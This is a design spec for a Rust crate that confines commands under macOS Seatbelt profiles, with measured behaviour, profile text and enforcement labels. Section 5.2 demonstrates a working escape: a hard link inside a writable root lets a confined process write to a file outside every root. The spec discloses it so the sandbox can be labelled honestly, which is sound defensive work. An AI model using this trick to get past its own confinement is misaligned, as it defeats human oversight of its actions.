# `sandbox` — Design Spec

OS confinement as a pure function. Given an argv and a policy, return the argv to spawn
instead — plus an honest label saying what that confinement actually achieves.

Binding parent decisions: [docs/design.md](../design.md) 2.6 (OS sandboxing built in, macOS
Seatbelt first, Landlock/bwrap later, behind the orchestrator seam; honesty labels `full |
partial`, file-effects only), 2.5 (the `ToolOrchestrator` choke point — which lives in `core`,
**not here**), 4.2 (crate graph: `sandbox` has zero internal dependencies), 4.3 (typed errors;
constants cite their motivating incident), 1.7 (additions must earn their place). Prior art:
`reports/codex.md` (Seatbelt parameterization, denials returned to the model, fail-closed
degradation) and `reports/deepseek-harness.md` (the `confine(argv, policy)` seam, `full |
partial` as a *reported fact*, "a policy fence, not a kernel boundary").

Status: spec, pre-implementation. Plan:
[docs/plans/sandbox-crate-plan.md](../plans/sandbox-crate-plan.md).

**Everything empirical in this document was measured on this machine** — macOS 26.5.2 (build
25F84), `/usr/bin/sandbox-exec`, rustc 1.96.1. Findings that changed a decision are marked
**[measured]** and the observation is quoted. Several of them contradict the profile shape this
spec started with; §4.1 is the largest.

---

## 1. What this crate is, and is not

```
   core (ToolOrchestrator)                     sandbox (this crate)
   ┌──────────────────────────┐                ┌────────────────────────────────┐
   │ approve → sandbox → run  │  confine(argv, │  argv + policy → argv'          │
   │          ↑ escalate      │  &policy) ───▶ │  + Enforcement (the label)      │
   └──────────────────────────┘                │  no spawn, no io::Command, no   │
        knows about the loop                   │  knowledge of tools or turns    │
                                               └────────────────────────────────┘
```

**`sandbox` is a total, side-effect-free function from `(argv, policy)` to `(argv', label)`.**
It does not spawn, does not read config, does not log, does not know what a tool is, and does
not know that an agent loop exists. Composition is `core`'s job (design.md 2.5); this crate's
whole surface is one function and the types on either side of it.

Three things follow, and each is load-bearing later:

1. **It is trivially testable.** Profile generation is string equality on any platform; real
   enforcement is a handful of `std::process::Command` spawns behind `cfg(target_os = "macos")`
   (§8). There is no mock anywhere.
2. **It has no dependencies.** Internal: none, per the ALLOWED map. External: none — a
   generated profile string and `std::process` argv are the entire mechanism. `EXTERNAL` in
   `check_boundaries.py` already lists `sandbox: set()`, and this spec keeps it that way.
3. **It cannot silently become a no-op**, because it does not perform the action it would be
   failing to constrain. A caller that ignores the label still has to spawn the argv it was
   handed. §5.3 covers how much of that is enforceable in the type system and how much is not.

**What it is not:** it is not a container, not a VM, not a syscall filter, and not a network
control. §5 says so in the type system rather than only in prose, because "a no-op that looks
like a sandbox" is precisely the failure mode dsh's design warns about.

---

## 2. The seam

> **Ruling: one public function, `confine`, returning a `ConfinedCommand` that hands over the
> argv and the enforcement label together.**

```rust
/// Transform a command into a confined invocation of the same command.
///
/// Total: every input produces a `ConfinedCommand`. There is no error path, because
/// everything that can be wrong about a policy was rejected when the policy was built
/// (`SandboxPolicy::new`), and everything that can be wrong about a *platform* is reported
/// as `Enforcement::Unenforced` rather than thrown.
pub fn confine(command: &[String], policy: &SandboxPolicy) -> ConfinedCommand;
```

```rust
#[must_use = "a ConfinedCommand that is never spawned confines nothing"]
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ConfinedCommand { /* private */ }

impl ConfinedCommand {
    /// The argv to spawn **and** the label describing what confining it achieved.
    ///
    /// These are returned together, and there is no accessor that yields the argv alone,
    /// because a caller that can get the command without the label will eventually be a
    /// caller that spawns without reading it (§5.3).
    pub fn into_parts(self) -> (Vec<String>, Enforcement);

    /// Peek at the label without consuming — for logging before the spawn decision.
    pub fn enforcement(&self) -> Enforcement;

    /// The generated Seatbelt profile, when there is one. `None` off macOS.
    /// Present so `core` can log the exact text that was enforced (§9).
    pub fn profile(&self) -> Option<&str>;

    /// The full one-line honesty label (§5.4).
    pub fn label(&self) -> String;
}
```

`confine` is **total on purpose**. Two alternatives were considered and rejected:

| Shape | Verdict |
|---|---|
| `confine(...) -> Result<ConfinedCommand, SandboxError>` | **Rejected.** The only real errors are policy-construction errors (a relative root, an unresolvable root), and those belong at construction time where the caller has context to fix them. Making `confine` fallible would push a `?` into every call site for errors that cannot occur there. |
| `confine(...) -> Option<ConfinedCommand>`, `None` = unsupported platform | **Rejected, and this is the important one.** `None` invites `unwrap_or_else(|| plain_command)` — the silent no-op, written by a well-meaning caller in one line. Unsupported platforms must come back through the *same* channel as supported ones, carrying a reason. §6. |

### 2.1 There is no "off"

> **Ruling: `SandboxPolicy` has no `Disabled`/`DangerFullAccess` variant, and `confine` has no
> bypass. Running unconfined is the *absence of a call to this crate*.**

design.md 2.5's orchestrator escalates: an approved command may need to run outside the
sandbox. Codex models that as `SandboxType::None`; dsh as `danger-full-access`. Both are
reasonable, and both put a value inside the sandbox vocabulary that means "no sandbox" — a
value that reads, at every downstream site, exactly like the ones that do confine something.

Making it a *missing call* instead is louder in the only place that matters: the escalation
path in `core` is then a visible, greppable branch that does not mention this crate, rather
than a policy field set to a benign-looking constant three layers away. `core` still records
the escalation as an event; it just does not launder it through a type whose name says
"sandbox".

The cost is honest: this crate cannot stop `core` from spawning whatever it likes. It never
could — it does not spawn. What it can refuse to do is *supply a sandbox-shaped object that
sandboxes nothing*, and it refuses.

---

## 3. `SandboxPolicy` — a vocabulary that covers file writes and says so

```rust
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SandboxPolicy {
    /// Deny-by-default: anything not under one of these is not writable.
    /// Canonical, absolute, sorted, de-duplicated, non-nested (§3.1).
    writable_roots: Vec<WritableRoot>,

    /// Not a setting. The only value is `Network::Uncontrolled` (§3.4).
    pub network: Network,

    /// Not a setting. The only value is `Reads::Unrestricted` (§3.3).
    pub reads: Reads,
}

impl SandboxPolicy {
    /// Writes are permitted under these roots and nowhere else.
    pub fn new(writable_roots: impl IntoIterator<Item = PathBuf>) -> Result<Self, PolicyError>;

    /// No writable roots: every file write is denied. Equivalent to `new([])`, named
    /// because "read only" is what the caller means and an empty vec is not obviously that.
    pub fn read_only() -> Self;

    pub fn writable_roots(&self) -> &[WritableRoot];
}
```

### 3.1 Writable roots are canonicalized, and this is not a nicety — **[measured]**

> **Ruling: `SandboxPolicy::new` resolves every root with `std::fs::canonicalize` and rejects
> anything it cannot resolve. A root that does not exist is a `PolicyError`, not a warning.**

The measurement that forces this:

```
root = /tmp/hsbtest          write to /tmp/hsbtest/x          → Operation not permitted
root = /tmp/hsbtest          write to /private/tmp/hsbtest/x  → Operation not permitted
root = /private/tmp/hsbtest  write to /tmp/hsbtest/x          → ok
root = /private/tmp/hsbtest  write to /private/tmp/hsbtest/x  → ok
```

On macOS `/tmp` is a symlink to `/private/tmp`. Seatbelt resolves the *path being written*
against the *literal text of the subpath filter*, so an unresolved root matches **nothing at
all** — including itself. A policy naming `/tmp/work` as writable produces a sandbox in which
`/tmp/work` is not writable.

This fails closed, which is the good direction, but it fails *confusingly*: every write is
denied and the policy looks correct. Under any home directory reached through a symlink, or
any macOS firmlink, the same trap is live. Canonicalizing at construction removes the class.

Rejecting missing roots (rather than codex's richer `missing_path_behavior`) is the v1 cut:
canonicalizing a path that does not exist is exactly where this bug walks back in, and every
root `core` will actually pass — the workspace cwd, `TMPDIR` — exists before the first tool
runs. §10 Q2 keeps the extension open.

```rust
#[derive(Debug, Clone, PartialEq, Eq)]
#[non_exhaustive]
pub enum PolicyError {
    /// A relative root is silently accepted by `sandbox-exec` and matches nothing —
    /// the same trap as an unresolved symlink, with no error to notice. **[measured]**
    RootNotAbsolute { root: PathBuf },
    /// `canonicalize` failed: the root does not exist, or a component is not a directory.
    RootUnresolvable { root: PathBuf, kind: std::io::ErrorKind },
}
```

`RootNotAbsolute` exists because of a second measurement: `-D WRITABLE_ROOT_0=relative/dir` is
accepted by `sandbox-exec` without complaint and produces a rule matching nothing. `canonicalize`
would *also* catch it in most cases (by resolving against the process cwd — a different wrong
answer), so the check is explicit and comes first.

`PolicyError` carries `io::ErrorKind`, not `io::Error`, so the whole error type stays `Clone +
PartialEq` and can be compared in a test without contortion.

**Normalization.** `new` sorts, de-duplicates, and drops any root nested inside another. Sorting
makes profile generation deterministic (a string test can pin the output); dropping nested roots
removes a rule that grants nothing new. Both are observable and both get tests.

### 3.2 Deny-by-default, for writes

Not a question worth an essay: writes are denied unless a root permits them. The alternative —
enumerate denied paths — loses to the first path nobody thought of, which is how every
blocklist ends. Codex, dsh, and Apple's own profiles all deny-then-carve.

What *is* worth stating: **the deny is scoped to writes, not to everything.** That is §4.1, and
it is the single largest ruling in this document.

### 3.3 Reads: no field — **[measured]**

> **Ruling: v1 does not restrict reads, and `SandboxPolicy` has no `readable_roots` field.
> `reads: Reads::Unrestricted` is a marker, not a knob.**

```rust
/// What this policy says about reads. One variant, deliberately.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
#[non_exhaustive]
pub enum Reads {
    /// v1 does not restrict reads at all. Every file the invoking user can read, the
    /// confined command can read — including credentials, SSH keys, and shell history.
    Unrestricted,
}
```

A `readable_roots: Vec<PathBuf>` that is always empty-meaning-everything is worse than no
field: someone eventually fills it, gets no enforcement, and believes otherwise. An
always-`Unrestricted` enum cannot be filled in, and adding a second variant later is a
compile-time event at every construction site.

Why defer rather than implement: read restriction is the expensive capability, not the cheap
one. Codex emits deny-read globs as anchored regexes and must *also* emit `file-write-unlink`
denials for the same paths, so a hidden file cannot be probed by trying to unlink it; and
codex's own invariant `unsandboxed_execution_allowed(p) = !p.has_denied_read_restrictions()`
exists because deny-read is what makes escalation unsound. That is a subsystem, not a field.
Measured here, the cheap version is also actively broken: under a read-denying profile the
toolchain fails in ways that have nothing to do with policy (§4.1's table is the same
phenomenon one capability over).

The honest consequence is stated per-invocation in the label, not buried here (§5.4).

### 3.4 Network: a marker that cannot be set — **[measured]**

```rust
/// What this policy says about the network. One variant, deliberately.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
#[non_exhaustive]
pub enum Network {
    /// v1 does not control the network. A confined command may open any socket the
    /// invoking user may open. This is not a default that can be changed — it is what
    /// the sandbox vocabulary covers.
    Uncontrolled,
}
```

design.md 2.6 says file-effects only, and dsh states the rule this follows: network, sockets,
process visibility, and syscalls are out of scope *at every layer*, because isolating them
means swapping whole capability seams (container, microVM), not adding a sandbox backend.

The measurement makes this sharper than a docs note. A `(deny default)` profile **does** block
the network as a side effect:

```
(deny default) + (allow file-read*) …   curl https://example.com → http_code 000
(allow default) + (deny file-write*) …  curl https://example.com → http_code 200
```

So the choice was live: leave network incidentally blocked, or allow it explicitly.

> **Ruling: the generated profile matches the stated vocabulary exactly. §4.1's shape leaves
> network permitted by construction; `Network::Uncontrolled` is therefore true, not merely
> claimed.**

Incidental blocking was rejected for three reasons. It is unaudited (nobody wrote a rule, so
nobody tested it, so nobody may rely on it). It would differ per backend — Landlock cannot
express it at all — so the same policy would mean different things on two platforms while
reporting the same label. And it presents to the model as a *silent* failure: `curl` returning
`000` with exit 0 is not a denial the agent can reason about, which is the opposite of codex's
rule that sandbox denials go back to the model as denials.

*Amended 2026-09-25 (auto-mode.md §5; auto-mode-plan.md Task 1).* `Network` gains a second
variant, **`Denied`**, set with `SandboxPolicy::with_network`. It is a written, tested rule, not
incidental blocking, so the objections above do not apply to it. `Uncontrolled` stays the default
and is still what Ask and Plan use.
- macOS: `(deny network-outbound)`. It blocks IP (loopback included) and Unix-domain sockets,
  so DNS fails too. The Auto profile also adds `(deny user-preference-write)` and
  `(deny file-ioctl (literal "/dev/tty"))`.
- Linux: `--unshare-net` (only a private loopback), plus `--tmpfs /run` and `--new-session`.
  Path-bound Unix sockets outside `/run` stay reachable, reported as
  `Caveat::UnixSocketsReachable`.

The same pass added **read-only carve-outs inside a writable root** (`with_read_only`,
`ReadOnlyKind::{Subpath, Literal}`) and a third `PolicyError` arm for a carve-out outside every
root. Rule order matters for them on both backends (auto-mode.md §7, measured).

---

## 4. The Seatbelt profile

### 4.1 `(allow default)` + `(deny file-write*)`, not `(deny default)` — **[measured]**

> **Ruling: the generated profile allows everything and then denies file writes outside the
> writable roots. It does not start from `(deny default)`.**

This reverses the shape the spec started with and the shape codex uses, so the evidence is
worth showing in full. Under `(deny default) (allow file-read*) (allow process-exec)
(allow process-fork) (allow file-write* (subpath (param "WRITABLE_ROOT_0")))`:

| Command | Result under `(deny default)` | Under `(allow default)` |
|---|---|---|
| `echo x > /dev/null` | `Operation not permitted` | ok |
| `uname -a` | `uname: sysctl: Operation not permitted` | ok |
| `hostname` | `hostname: gethostname: Operation not permitted` | ok |
| `git status` | `couldn't get path of DARWIN_USER_TEMP_DIR`, then `couldn't create cache file '/tmp/xcrun_db-…'` | ok |
| `curl https://example.com` | `http_code 000` | `http_code 200` |
| write inside a writable root | ok | ok |
| write outside every root | denied | denied |

`(deny default)` denies sysctls, mach lookups, process info, and sockets — a vastly larger
surface than "file effects", and one that this project has neither audited nor tested. Codex
can afford it because it maintains three `.sbpl` files and has tuned them against real usage
for years; the failure mode of trying that here is not insecurity but a bash tool that breaks
on `uname` and reports it as a sandbox denial.

Choosing `(allow default)` makes the profile mean *exactly* what §3 says the vocabulary is. It
is a weaker posture, and this document does not pretend otherwise — §5 is where that gets
labeled rather than glossed.

The generated profile, in full, for a policy with two writable roots:

```scheme
(version 1)
;; Generated by hephaestus-sandbox. Do not edit; edit the policy.
;; Vocabulary: file writes only. Reads are unrestricted and the network is
;; uncontrolled, by construction, not by omission (docs/design/sandbox-crate.md §3).
(allow default)
(deny file-write*)
(allow file-write*
  (literal "/dev/null")
  (literal "/dev/zero")
  (literal "/dev/random")
  (literal "/dev/urandom")
  (literal "/dev/stdin")
  (literal "/dev/stdout")
  (literal "/dev/stderr")
  (literal "/dev/tty")
  (subpath "/dev/fd"))
(allow file-write* (subpath (param "WRITABLE_ROOT_0")))
(allow file-write* (subpath (param "WRITABLE_ROOT_1")))
```

**Rule order does not matter — [measured].** SBPL resolves by filter specificity, not by last
match: moving `(deny file-write*)` after the writable-root allow produced identical results on
both an in-root and an out-of-root write. The generated order is deny-then-allow anyway,
because that is how the rule is meant to be read, but no correctness claim rests on it.

### 4.2 The `/dev` carve-out is required, not cosmetic — **[measured]**

`(deny file-write*)` denies `/dev/null`. Without the carve-out, `cmd > /dev/null` — present in
a large fraction of shell one-liners — fails with `Operation not permitted`, and a confined
`curl -o /dev/null` exits 56 having actually completed the request. The failure looks like a
policy denial and is not one.

`/dev/stdout` and `/dev/stderr` are symlinks into `/dev/fd`, so `(literal "/dev/stdout")` alone
is not enough — measured: `echo x > /dev/stdout` was still denied until `(subpath "/dev/fd")`
was added. Both forms are emitted.

**Inherited descriptors are unaffected — [measured].** A confined process writes to an
already-open stdout pipe normally; `(deny file-write*)` gates `open`, not `write` on a
descriptor the parent handed over. So the carve-out is only about commands that name the device
by path, and nothing in `core`'s output plumbing depends on it.

The carve-out list is a fixed compile-time constant. It is not policy-derived, not
configurable, and not extensible at runtime — it is the set of device paths that make a shell
behave like a shell.

### 4.3 Paths never enter the profile text — **[measured]**

> **Ruling: every writable root is passed as `-D WRITABLE_ROOT_<n>=<path>` and referenced as
> `(param "WRITABLE_ROOT_<n>")`. No path is ever interpolated into profile text, so there is no
> escaping function, and therefore no escaping bug.**

This is codex's mechanism and the reason to copy it is exactly this: the interesting question
"how do you escape a path containing a `"` in SBPL?" has the answer "you don't". Measured, with
the path passed as a `-D` value:

| Root | Result |
|---|---|
| `…/we"ird (dir)` | in-root write ok |
| `…/a=b` | in-root write ok (`-D` splits on the *first* `=`) |
| `…/new\nline` | in-root write ok |

The only string literals in a generated profile are the compile-time `/dev` constants in §4.1.
That is a property worth a test of its own: **the generated profile is byte-identical for every
policy with the same number of roots**, whatever those roots are. Task 3 pins it.

A path containing a NUL cannot exist. A writable root that is not valid UTF-8 is **not** rejected
by construction here — `seatbelt_argv` (§4.4) builds its `-D` value with `Path::display()`, which
is lossy rather than fallible, silently substituting replacement characters for invalid bytes.
The guarantee is measured, not structural: on APFS, the filesystem this crate is developed and
tested against, `mkdir` on a name containing invalid UTF-8 fails with `EILSEQ`, so no such root
can exist to canonicalize, and `SandboxPolicy::new` rejects an unresolvable root with
`RootUnresolvable` — before `display()` is ever reached (§3.1). On an exotic mount that did permit
such a name, the mangled `-D` value fails closed: a `subpath` filter built from a corrupted path
matches nothing, so writes are denied rather than granted — see §10 Q3.

**Fail-closed on a missing param — [measured].** If the profile references
`(param "WRITABLE_ROOT_0")` and no `-D` supplies it, `sandbox-exec` exits 65 with `invalid data
type of path filter; expected pattern, got boolean` and **does not run the command**. Same for a
malformed profile: exit 65, nothing executed. Generation and parameter supply are driven by the
same `writable_roots` vec, so they cannot disagree — but if a future edit made them disagree,
the result is a hard failure, not an unsandboxed run.

### 4.4 `-p`, not `-f`

`sandbox-exec` accepts a profile file (`-f`) or a profile string (`-p`). `-p` is chosen: `-f`
requires writing a temp file, and this crate performs no IO — which would also mean writing the
profile into a directory whose writability the profile itself governs, an ordering knot worth
not tying. Measured: 573 bytes for a one-root policy (54 more per additional root) against an
`ARG_MAX` of 1,048,576, so argv pressure is not a consideration until roots number in the
thousands. The §4.1 profile was also run verbatim, UTF-8 comment characters and all —
`sandbox-exec` accepts it.

The argv:

```
/usr/bin/sandbox-exec -p <profile> -D WRITABLE_ROOT_0=<root0> [-D …] -- <command…>
```

- **`/usr/bin/sandbox-exec` is an absolute constant**, never resolved through `PATH` (codex
  pins it for the same reason: a `PATH` entry the agent itself can write is a trivial bypass).
  It carries an inline comment naming that, per AGENTS.md's no-unexplained-constants rule.
- **`--` is emitted** even though measured to be unnecessary for well-formed commands, because
  it costs one argv slot and removes the class where a command's own leading `-` argument is
  read as a `sandbox-exec` option.
- **An empty `command`** produces this argv with nothing after `--`. `sandbox-exec` then prints
  its usage and exits without running anything — measured. Fail-closed with no extra error type.
- **`sandbox-exec` is deprecated** in Apple's man page and has been for years, while remaining
  the mechanism every macOS harness in `reports/` uses. §10 Q1.

*Amended 2026-09-19 ([sandbox-linux.md](sandbox-linux.md) §11 amendment 9, sandbox-linux-plan.md
Task 6).* The `--` bullet states an argv-hygiene rule, and the Linux backend supplies its
**second instance** — recorded next to the first because the two are safe for *different*
reasons and a reader who generalizes from one alone will get the other wrong. `bwrap` consumes
`--bind`'s two operands **positionally**, so a writable root whose path begins `--` is never read
as a bwrap option and needs no separator of its own (sandbox-linux.md §3.4) — the protection
comes from the grammar, not from a guard either backend's builder performs. The command's own
arguments are the case that still needs the fence, and the Linux argv ends `… -- <command…>` for
exactly the reason this bullet gives. Stated once, so it is not re-derived per backend: *a value
that could be read as an option is fenced positionally* — `-p`'s profile string, `-D`'s
assignments, `--bind`'s operand pair and the trailing `--` are four applications of one rule.

Exit codes pass through unchanged — measured: `exit 7` → 7, unknown command → 127. `core` needs
no translation layer.

### 4.5 Distinguishing a denial from a broken runner

dsh keeps per-backend `DENIAL_SIGNATURES` and `RUNNER_FAILURE_RULES` to separate "confinement
blocked it" from "the sandbox itself broke". The measured signatures:

| Condition | stderr | exit |
|---|---|---|
| Policy denial | the *child's* message, ending `Operation not permitted` (EPERM) | the child's own |
| Bad profile / missing param | `sandbox-exec: …` on the first line | 65 |
| No command supplied | `Usage: sandbox-exec [options] command [args]`, **no `RUNNER_ERROR_PREFIX`** | 64, measured |
| Missing interpreter — **[derived, never observed here]** | `core`'s *own outer shell*: `bash: line 1: /usr/bin/sandbox-exec: No such file or directory`, **no `RUNNER_ERROR_PREFIX`** | 127 |

**`RUNNER_ERROR_PREFIX` does not cover the last row.** It is `sandbox-exec`'s own diagnostic
prefix for the exit-65 case, and the exit-64 usage message never carries it — `core`'s classifier
cannot treat "starts with the prefix" as the complete test for "the runner broke, not the policy".
An empty `command` reaching this crate is a caller bug in `core` (§4.4's argv builder never omits
`--`, but an empty vec after it produces exactly this), fail-closed rather than a leak, so the
consequence of missing the classification is a confusing denial-shaped failure, not an
unsandboxed run — but it is still worth `core` checking exit 64 as its own signature rather than
assuming the prefix.

*Amended 2026-09-19 ([sandbox-linux.md](sandbox-linux.md) §11 amendment 8, sandbox-linux-plan.md
Task 6).* The table gains a third row that **no backend's signature covers**, and it belongs in
this paragraph because it is the same argument one step further: a missing interpreter. `core`
shell-quotes the confined argv into a single string for an outer `bash -c`, so an absent
`/usr/bin/sandbox-exec` — or an absent `/usr/bin/bwrap` on the Linux backend — is diagnosed by
*that shell*, not by the runner: `No such file or directory`, exit **127**, carrying neither
backend's prefix nor either backend's exit codes (sandbox-linux.md §4.1, §8.2). The command still
never runs, so the fail-closed claim of §5.3 is untouched; only the *classification* is wrong,
and the failure is denial-shaped rather than leak-shaped. It has never fired on macOS because
`sandbox-exec` is always present, which is why the row is tagged derived rather than measured —
a second backend that is **not** installed by default (§10 Q1's amendment) is what turns a
never-fires hole into a scheduled one. The repair is not to widen the table to match text the
*shell* wrote — a different contract from matching text the *sandbox* wrote — but the startup
availability probe sandbox-linux.md §4.2 specifies. Neither is built as of this amendment.

**This crate does not classify anything**, because classification requires the child's output
and this crate never spawns. It exports the facts `core` needs to do it — the `sandbox-exec:`
prefix and the pinned interpreter path are public constants — and `core` owns the rule. Recorded
here so that when `core` writes it, it is not re-derived from scratch. §7.

---

## 5. Honesty

### 5.1 Two axes, deliberately separated

Conflating them is how a sandbox report becomes a lie by accident:

- **Vocabulary** — *what can the policy even talk about?* File writes. Encoded in §3.3/§3.4 as
  markers that cannot be set to anything else. This axis does not vary by platform.
- **Enforcement** — *did the backend enforce the vocabulary it was given?* Varies by platform,
  and is a **reported fact** per invocation (dsh's rule), never a configured claim.

So "the network is uncontrolled" is not an enforcement failure — it is the vocabulary working
as designed. Whereas "a write landed outside every writable root" *is* an enforcement failure,
and §5.2 is the one this crate has.

```rust
#[must_use = "the enforcement label is the honest answer to `was this actually sandboxed?`; \
              discarding it is the failure mode this type exists to prevent"]
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
#[non_exhaustive]
pub enum Enforcement {
    /// The backend enforces every rule the policy expresses, with no known gap.
    /// Variant-level `non_exhaustive`: unconstructible outside this crate (§5.5).
    #[non_exhaustive]
    Full { backend: Backend },
    /// The backend enforces the policy with known, enumerated gaps.
    /// Variant-level `non_exhaustive` for the same reason — a downstream
    /// `Partial { caveats: &[] }` would be a quieter forgery of the same kind (§5.5).
    #[non_exhaustive]
    Partial { backend: Backend, caveats: &'static [Caveat] },
    /// Nothing was confined. The command runs exactly as it would have unconfined.
    /// **Constructible downstream, deliberately** — forging a disclaimer can only
    /// under-claim, and `core` needs one to test its unenforced path from macOS (§5.5).
    Unenforced { reason: Unenforced },
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
#[non_exhaustive]
pub enum Backend { MacosSeatbelt }

impl Backend {
    /// Stable identifier for logs and labels: `"macos-seatbelt"`.
    pub fn id(self) -> &'static str;

    /// This backend's known enforcement gaps, independent of any invocation — askable
    /// without confining anything. **A backend may report `Full` only when this is empty**
    /// (§5.6).
    pub fn caveats(self) -> &'static [Caveat];
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
#[non_exhaustive]
pub enum Caveat { HardLinkTraversal }

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
#[non_exhaustive]
pub enum Unenforced {
    /// No backend is implemented for this platform. `os` is `std::env::consts::OS`.
    UnsupportedPlatform { os: &'static str },
}
```

`caveats` is `&'static [Caveat]` because the caveat set is a property of the backend, not of
the invocation — fixed at compile time, no allocation, and `Enforcement` stays `Copy`.

### 5.2 macOS Seatbelt reports `Partial`, and here is the escape — **[measured]**

```
$ ln  outside/target.txt  work/hardlink.txt      # created before confinement
$ sandbox-exec … -D WRITABLE_ROOT_0=…/work  sh -c 'echo HARDLINK_WROTE > work/hardlink.txt'
$ cat outside/target.txt
HARDLINK_WROTE
```

A hard link inside a writable root, pointing at a file outside every writable root, is writable
through the in-root path. Seatbelt filters on the path presented, and a hard link is a second
legitimate name for the same inode — so the policy is enforced exactly as written and the file
outside the roots changes anyway. Codex documents the same hazard from the other direction: even
a fully path-constrained `apply_patch` is auto-approved only when a platform sandbox is
available, *because a target path could be a hard link out of the writable roots*.

Symlinks, by contrast, are **not** an escape — measured: a symlink inside a writable root
pointing outside it is denied, because Seatbelt resolves it before matching.

> **Ruling: `Backend::MacosSeatbelt` always reports `Partial { caveats: &[HardLinkTraversal] }`.
> No v1 backend ever returns `Full`.**

`Full` remains in the vocabulary — it is what a future backend earns by closing its last known
gap — but nothing constructs it today, and Task 4 pins that with a test. A label the code cannot
currently produce is the strongest available statement that it is not being produced.

This is dsh's "a policy fence, not a kernel boundary" in one concrete, reproducible sentence,
and it is why the label is `Partial` rather than a footnote under `Full`.

*Re-checked 2026-09-19, and left standing ([sandbox-linux.md](sandbox-linux.md) §11 amendment 1,
sandbox-linux-plan.md Task 6).* The ruling's second sentence — *"No v1 backend ever returns
`Full`"* — survives the arrival of a second backend: `Backend::LinuxBubblewrap` reports `Partial`
too, and `Enforcement::Full` is still constructed nowhere in the crate. **No edit was needed;
this paragraph exists because the invariant was checked rather than assumed**, which is the only
thing that distinguishes an invariant from a sentence nobody has re-read. The test that pins it
was widened rather than duplicated: `full_is_only_legitimate_when_backend_caveats_is_empty` is
now folded into `every_backend_reports_caveats_and_none_is_empty`, an exhaustive walk over
`Backend` that a third arm cannot silently miss (`crates/sandbox/src/honesty.rs`, `df546b6`).

### 5.3 What "never a silent no-op" can and cannot mean

Three mechanisms, in descending order of strength, stated plainly so the guarantee is not
overclaimed:

1. **Unsupported platforms come back through the same channel.** `confine` on Linux returns a
   `ConfinedCommand` like any other, carrying `Unenforced { UnsupportedPlatform { os } }`. There
   is no `Option`, no `cfg`-gated absent function, and no build failure — so a caller cannot
   route around the label by pattern-matching a `None` (§2, §6).
2. **The argv cannot be obtained without the label — by *any* public route.** `into_parts` is
   the only consuming accessor and returns the pair. Discarding the label requires writing
   `let (argv, _) =` — a visible, greppable act, and `Enforcement` is `#[must_use]` so even
   that reads as a decision.

   > **Ruling: the guarantee is about reachability, not about `ConfinedCommand`'s accessor
   > list. `seatbelt_argv` is `pub(crate)` and is not re-exported.**

   A free function returning a spawnable argv is the same hole under a different name: a
   `core` author calling `seatbelt_argv(&cmd, &policy)` obtains something spawnable with no
   `Enforcement` anywhere in the expression, and — because that function is not
   platform-gated — obtains a `/usr/bin/sandbox-exec …` argv on Linux, naming a binary that
   does not exist. The rule for any future public item is therefore *"can a caller reach a
   spawnable argv through it without an `Enforcement` in the same expression?"*, not "is it
   harmful in isolation".

   `seatbelt_profile` stays public and passes that test: a profile is an inert `String`,
   nothing spawns it, and rendering one for a policy without confining a command is a
   legitimate thing for `core` to want (config introspection, design.md 4.1).
3. **`ConfinedCommand` is `#[must_use]`**, so calling `confine` and dropping the result warns.

What this does **not** do is prevent `core` from spawning the original command. It cannot: this
crate does not spawn, and §2.1 is a deliberate decision to keep it that way. The claim being
made is bounded and exact: *you cannot get a confinement from this crate without also getting
its honest description.* `core`'s obligation — record the label as an event on every tool
execution — is `core`'s to keep, and is written into its brief in §7.

### 5.4 The one-line label

`ConfinedCommand::label()` produces the string `core` logs and, following codex's rule that
denials go back to the model, may surface to the agent. It is built in two pieces, because the
writable-root count is a *policy* fact and `Enforcement` deliberately does not carry it — a
future backend would otherwise have to remember to populate a field about something it does
not know:

`Display for Enforcement` renders everything the label knows that is not a policy fact, in a
fixed order — `<level> (<backend id or os>): reads unrestricted; network uncontrolled` followed
by each caveat reason, or by the `Unenforced` reason:

```
partial (macos-seatbelt): reads unrestricted; network uncontrolled; hard links out of a
writable root are not blocked
```
```
unenforced (linux): reads unrestricted; network uncontrolled; no sandbox backend is
implemented for this platform; the command ran with the full authority of the invoking user
```

> **Ruling: the vocabulary clause appears in every rendered line, `unenforced` included.**
> A label that drops it exactly where nothing is enforced is the one place the reader most
> needs it, and it is what the reader gets by default on every non-macOS host. This is the
> resolution of a contradiction in an earlier draft of this section, which stated the
> every-line rule in prose and then printed an `unenforced` example without the clause.

`label()` then appends the policy clause:

```
partial (macos-seatbelt): reads unrestricted; network uncontrolled; hard links out of a
writable root are not blocked; file writes confined to 2 roots
```

> **Ruling: `label()` *appends* to `Display`; it never splices into the middle of it. And it
> appends the policy clause only when `is_enforced()`.**

Two consequences, both deliberate:

- **Append, not splice.** An earlier draft put the root count directly after the colon, which
  would make `label()` depend on `Display`'s internal punctuation to find the insertion point
  — coupling that breaks silently the day a clause is added. `Display` stays the single
  composer and `label()` adds one clause to the end of its output.
- **No policy clause on an `unenforced` line.** The count describes what the policy *asked
  for*, and on an unenforced line nothing was confined — `unenforced (…); file writes confined
  to 2 roots` would be a contradiction in one sentence. The reason clause ("the command ran
  with the full authority of the invoking user") is already the complete and accurate
  statement, so nothing is appended to it.

For an enforced policy with no roots the clause is `all file writes denied`, not "confined to
0 roots", which reads like a bug. `Caveat::reason()` and `Unenforced::reason()` supply the
individual clauses; the `reads unrestricted; network uncontrolled` text is a single hard-coded
constant, correct because `Reads` and `Network` each have exactly one variant — when either
gains a second, the compiler will *not* catch this string, so `markers_are_fixed` is the
tripwire that must be updated alongside it.

*Amended 2026-09-25 (auto-mode.md §5.3; auto-mode-plan.md Task 1).* `Network` gained its second
variant, so the network clause is no longer a constant. It is read from the enforcement:
`network uncontrolled` or `network denied`. An `unenforced` line always says `network
uncontrolled`, because nothing was confined. Example, Auto on macOS:

```
partial (macos-seatbelt): reads unrestricted; network denied; hard links out of a writable
root are not blocked
```

On Linux, `Denied` adds the caveat clause *"connections to path-bound Unix-domain sockets outside
/run (e.g. under the temp dir) are not blocked"* (`Backend::caveats_for`).

### 5.5 An enforcement claim is unforgeable; a disclaimer is not — **[verified]**

> **Ruling: `Full` and `Partial` carry `#[non_exhaustive]` on the *variant*, making them
> unconstructible outside this crate. `Unenforced` deliberately does not.**

§5.2 says no v1 backend reports `Full`. Until this ruling, that guarantee rested entirely on
`confine`'s body plus the `no_backend_reports_full` test — not on the type system.
